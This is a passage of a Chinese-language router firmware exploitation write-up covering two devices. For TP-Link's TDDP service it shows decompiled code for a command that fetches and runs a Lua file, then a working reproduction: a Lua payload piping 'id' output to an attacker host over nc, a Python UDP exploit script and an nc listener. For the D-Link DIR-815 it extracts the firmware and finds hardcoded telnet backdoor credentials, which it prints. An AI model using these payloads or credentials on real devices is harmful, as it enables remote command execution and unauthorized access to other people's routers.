    case 7:
      printf("[%s():%d] TDDPv1: receive CMD_CANCEL_TEST\n", "tddp_parserVerOneOpt", 648);
      v9 = sub_ADDC(a1);
      if ( !a1
        || (*(_DWORD *)(a1 + 44) & 4) == 0
        || (*(_DWORD *)(a1 + 44) & 8) == 0
        || (*(_DWORD *)(a1 + 44) & 0x10) == 0 )
      {
        *(_DWORD *)(a1 + 44) &= ~2u;
      }
      *(_DWORD *)(a1 + 32) = 0;
      *(_DWORD *)(a1 + 44) &= ~1u;
      break;
    case 8:
      printf("[%s():%d] TDDPv1: receive CMD_REBOOT_FOR_TEST\n", "tddp_parserVerOneOpt", 702);
      *(_DWORD *)(a1 + 44) &= ~1u;
      v9 = 0;
      break;
    case 0xA:
      printf("[%s():%d] TDDPv1: receive CMD_GET_PROD_ID\n", "tddp_parserVerOneOpt", 643);
      v9 = sub_9C24(a1);
      break;
    case 0xC:
      printf("[%s():%d] TDDPv1: receive CMD_SYS_INIT\n", "tddp_parserVerOneOpt", 615);
      if ( a1 && (*(_DWORD *)(a1 + 44) & 2) != 0 )
      {
        *(_BYTE *)(v7 + 1) = 4;
        *(_BYTE *)(v7 + 3) = 0;
        *(_BYTE *)(v7 + 2) = 1;
        *(_DWORD *)(v7 + 4) = htonl(0);
        v2 = ((unsigned __int8)v8[9] << 8) | (unsigned __int8)v8[8];
        *(_BYTE *)(v7 + 8) = v8[8];
        *(_BYTE *)(v7 + 9) = HIBYTE(v2);
        v9 = 0;
      }
      else
      {
        *(_DWORD *)(a1 + 44) &= ~1u;
        v9 = -10411;
      }
      break;
    case 0xD:
      printf("[%s():%d] TDDPv1: receive CMD_CONFIG_PIN\n", "tddp_parserVerOneOpt", 682);
      v9 = sub_A97C(a1);
      break;
    case 0x30:
      printf("[%s():%d] TDDPv1: receive CMD_FTEST_USB\n", "tddp_parserVerOneOpt", 687);
      v9 = sub_A3C8(a1);
      break;
    case 0x31: //漏洞点
      printf("[%s():%d] TDDPv1: receive CMD_FTEST_CONFIG\n", "tddp_parserVerOneOpt", 692);
      v9 = sub_A580(a1);
      break;
    default:
      printf(
        "[%s():%d] TDDPv1: receive unknown type: %d\n",
        "tddp_parserVerOneOpt",
        713,
        *(unsigned __int8 *)(a1 + 45084));
      *(_BYTE *)(v7 + 1) = v8[1];
      *(_BYTE *)(v7 + 3) = 2;
      *(_BYTE *)(v7 + 2) = 2;
      *(_DWORD *)(v7 + 4) = htonl(0);
      v3 = ((unsigned __int8)v8[9] << 8) | (unsigned __int8)v8[8];
      *(_BYTE *)(v7 + 8) = v8[8];
      *(_BYTE *)(v7 + 9) = HIBYTE(v3);
      v9 = -10302;
      break;
  }
  *a2 = ntohl((*(unsigned __int8 *)(v7 + 7) << 24) | (*(unsigned __int8 *)(v7 + 6) << 16) | (*(unsigned __int8 *)(v7 + 5) << 8) | *(unsigned __int8 *)(v7 + 4))
      + 12;
  return v9;
}
```

查看漏洞函数：

```c++
int __fastcall sub_A580(int a1)
{
  void *v1; // r0
  __int16 v2; // r2
  int v3; // r3
  int v4; // r3
  __int64 v5; // r0
  char name[64]; // [sp+8h] [bp-E4h] BYREF
  _BYTE v10[64]; // [sp+48h] [bp-A4h] BYREF
  char s[64]; // [sp+88h] [bp-64h] BYREF
  int v12; // [sp+C8h] [bp-24h]
  _BYTE *v13; // [sp+CCh] [bp-20h]
  int v14; // [sp+D0h] [bp-1Ch]
  int v15; // [sp+D4h] [bp-18h]
  char *v16; // [sp+D8h] [bp-14h]
  int v17; // [sp+DCh] [bp-10h]
  int v18; // [sp+E0h] [bp-Ch]
  char *v19; // [sp+E4h] [bp-8h]

  v18 = 1;
  v17 = 4;
  memset(s, 0, sizeof(s));
  memset(v10, 0, sizeof(v10));
  v1 = memset(name, 0, sizeof(name));
  v16 = 0;
  v15 = luaL_newstate(v1);
  v19 = (char *)(a1 + 45083);
  v14 = a1 + 82;
  v13 = (_BYTE *)(a1 + 45083);
  v12 = a1 + 82;
  *(_BYTE *)(a1 + 83) = 49;
  *(_DWORD *)(v12 + 4) = htonl(0);
  *(_BYTE *)(v12 + 2) = 2;
  v2 = ((unsigned __int8)v13[9] << 8) | (unsigned __int8)v13[8];
  v3 = v12;
  *(_BYTE *)(v12 + 8) = v13[8];
  *(_BYTE *)(v3 + 9) = HIBYTE(v2);
  if ( *v13 == 1 )
  {
    v19 += 12;
    v14 += 12;
  }
  else
  {
    v19 += 28;
    v14 += 28;
  }
  if ( !v19 )
    goto LABEL_20;
  sscanf(v19, "%[^;];%s", s, v10);
  if ( !s[0] || !v10[0] )
  {
    printf("[%s():%d] luaFile or configFile len error.\n", "tddp_cmd_configSet", 555);
LABEL_20:
    *(_BYTE *)(v12 + 3) = 3;
    return sub_13018(-10303, "config set failed");
  }
  v16 = inet_ntoa(*(struct in_addr *)(a1 + 4));
  sub_91DC("cd /tmp;tftp -gr %s %s &", s, v16); //进入/tmp目录 执行tftp 并从连接TFTP服务器上下载文件
  sprintf(name, "/tmp/%s", s);
  while ( v17 > 0 )
  {
    sleep(1u);
    if ( !access(name, 0) )
      break;
    --v17;
  }
  if ( !v17 )
  {
    printf("[%s():%d] lua file [%s] don't exsit.\n", "tddp_cmd_configSet", 574, name);
    goto LABEL_20;
  }
  if ( v15 )
  {
    luaL_openlibs(v15);
    v4 = luaL_loadfile(v15, name);
    if ( !v4 )
      v4 = lua_pcall(v15, 0, -1, 0);
    lua_getfield(v15, -10002, "config_test", v4);
    lua_pushstring(v15, v10);
    lua_pushstring(v15, v16);
    lua_call(v15, 2, 1);
    v5 = lua_tonumber(v15, -1);
    v18 = sub_16EC4(v5, HIDWORD(v5));
    lua_settop(v15, -2);
  }
  lua_close(v15);
  if ( v18 )
    goto LABEL_20;
  *(_BYTE *)(v12 + 3) = 0;
  return 0;
}
```

复现该漏洞需要TFTP服务：

```bash
sudo apt install atftpd
```

并修改/etc/default/atftpd文件：

```
USE_INETD=false
OPTIONS="--tftpd-timeout 300 --retry-timeout 5 --mcast-port 1758 --mcast-addr 239.239.239.0-255 --mcast-ttl 1 --maxthread 100 --verbose=5 /tftpboot"
```

创建/ftfpboot文件夹，权限777，文件夹下创建payload文件，写入以下，其中10.10.10.1为攻击者IP，137为反弹shell的端口。

```lua
function config_test(config)
    os.execute("id | nc 10.10.10.1 1337")
end
```

攻击脚本：

```python
import sys,binascii,socket
port_send=1040
port_receive=61000
tddp_ver="01"
tddp_command="31"
tddp_req="01"
tddp_reply="00"
tdpp_padding="%0x16X"%00
tddp_packet="".join([tddp_ver,tddp_command,tddp_req,tddp_reply,tddp_padding])
sock_receive=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
sock_receive.bind(('',port_receive))
socke_send=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
packet=binascii.unhexlify(tddp_packet)
argument="%s;arbitrary"%sys.argv[2]
packet=packet+argument.encode()
sock_send.sendto(packet,(sys.argv[1],port_send))
sock_send.close()
response,addr=socke_receive.recvfrom(1024)
r=response.encode('hex')
print(r)
```

监听1337端口：

```bash
nc -lnvp 1337
```

### D-Link DIR-815 后门漏洞

固件下载：<https://legacyfiles.us.dlink.com/DIR-815/REVA/FIRMWARE/DIR-815_REVA_FIRMWARE_v1.01.ZIP>

这个直接解压binwalk会报错，得先安装sasquatch并打补丁：

```bash
git clone https://github.com/devttys0/sasquatch.git
cd sasquatch
wget https://github.com/devttys0/sasquatch/pull/47.patch && patch -p1 < 47.patch
sudo ./build.sh
```

然后解压：

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ binwalk -Me ./dir815_FW_102.bin

Scan Time:     2024-10-17 04:39:46
Target File:   /home/kali/Desktop/dir815_FW_102.bin
MD5 Checksum:  b2d6476de9b8270255dd6cb6329eb51d
Signatures:    411

DECIMAL       HEXADECIMAL     DESCRIPTION
--------------------------------------------------------------------------------
0             0x0             DLOB firmware header, boot partition: "dev=/dev/mtdblock/2"
108           0x6C            LZMA compressed data, properties: 0x5D, dictionary size: 33554432 bytes, uncompressed size: 3017436 bytes
983148        0xF006C         PackImg section delimiter tag, little endian size: 8399360 bytes; big endian size: 2785280 bytes
...
983180        0xF008C         Squashfs filesystem, little endian, version 4.0, compression:lzma, size: 2783169 bytes, 1526 inodes, blocksize: 262144 bytes, created: 2012-01-19 04:03:49

Scan Time:     2024-10-17 04:39:47
Target File:   /home/kali/Desktop/_dir815_FW_102.bin.extracted/6C
MD5 Checksum:  e9da4a0f342b4fc9956f725fdb46f640
Signatures:    411

DECIMAL       HEXADECIMAL     DESCRIPTION
--------------------------------------------------------------------------------
1227270       0x12BA06        PGP RSA encrypted session key - keyid: 801000 EA RSA Encrypt-Only 1024b
1227374       0x12BA6E        PGP RSA encrypted session key - keyid: 801000 EA RSA Encrypt-Only 1024b
2096096       0x1FFBE0        MySQL MISAM compressed data file Version 8
2096332       0x1FFCCC        MySQL MISAM compressed data file Version 8
2445344       0x255020        Linux kernel version 2.6.33
2487024       0x25F2F0        CRC32 polynomial table, little endian0
2643904       0x2857C0        Neighborly text, "NeighborSolicitstunnel6 init(): can't add protocol"
2643924       0x2857D4        Neighborly text, "NeighborAdvertisementst add protocol"
2648675       0x286A63        Neighborly text, "neighbor %.2x%.2x.%.2x:%.2x:%.2x:%.2x:%.2x:%.2x lost on port %d(%s)(%s)"
```

收集文件系统信息：

```bash
┌──(kali㉿kali)-[~/Desktop/_dir815_FW_102.bin.extracted]
└─$ python3 /home/kali/Tools/trommel/trommel.py -p squashfs-root -o result.json -d ./

__ __|  _ \   _ \   \  |  \  | ____| |
   |   |   | |   | |\/ | |\/ | __|   |
   |   __ <  |   | |   | |   | |     |
  _|  _| \_\\___/ _|  _|_|  _|_____|_____|

TROMMEL is working to sift through the directory of files.

Results will be saved to 'result.json_TROMMEL_20241017_063143'.

TROMMEL file hashes will be saved to 'result.json_TROMMEL_Hash_Results_20241017_063143'

Based on the binary 'busybox' the instruction set architecture is MIPS.
```

文件result.json_TROMMEL_20241017_063143中内容部分有：

```json
__ __|  _ \   _ \   \  |  \  | ____| |
   |   |   | |   | |\/ | |\/ | __|   |
   |   __ <  |   | |   | |   | |     |
  _|  _| \_\\___/ _|  _|_|  _|_____|_____|

TROMMEL Results File Name: result.json
Directory: squashfs-root
There are 1368 total files within the directory.

Results could be vulnerabilities. These results should be verified as false positives may exist.

Based on the binary 'busybox' the instruction set architecture is MIPS.
The BusyBox binary found is BusyBox v1.14.1 [may need to emulate environment]
...
Non-Plain Text File, telnet binary file: squashfs-root/etc/init0.d/S80telnetd.sh
Non-Plain Text File, telnetd binary file: squashfs-root/etc/init0.d/S80telnetd.sh
Plain Text File, Keyword: 'telnet', File: squashfs-root/etc/init0.d/S80telnetd.sh, Keyword Hits in File: 3
...
```

找到/etc/init0.d/S80telnetd.sh文件：

```bash
#!/bin/sh
echo [$0]: $1 ... > /dev/console
if [ "$1" = "start" ]; then
    if [ -f "/usr/sbin/login" ]; then
        image_sign=`cat /etc/config/image_sign`
        telnetd -l /usr/sbin/login -u Alphanetworks:$image_sign -i br0 &
    else
        telnetd &
    fi
else
    killall telnetd
fi
```

可以看到image_sign中的数据在telnetd服务中用作Alphanetworks账户的密码，并启动了telnetd服务。继续跟进/etc/config/image_sign文件：

```
wrgnd08_dlob_dir815
```

复现时，用账户Alphanetworks和密码wrgnd08_dlob_dir815进行登录Telnet服务，服务端口拿Nmap扫，为23。
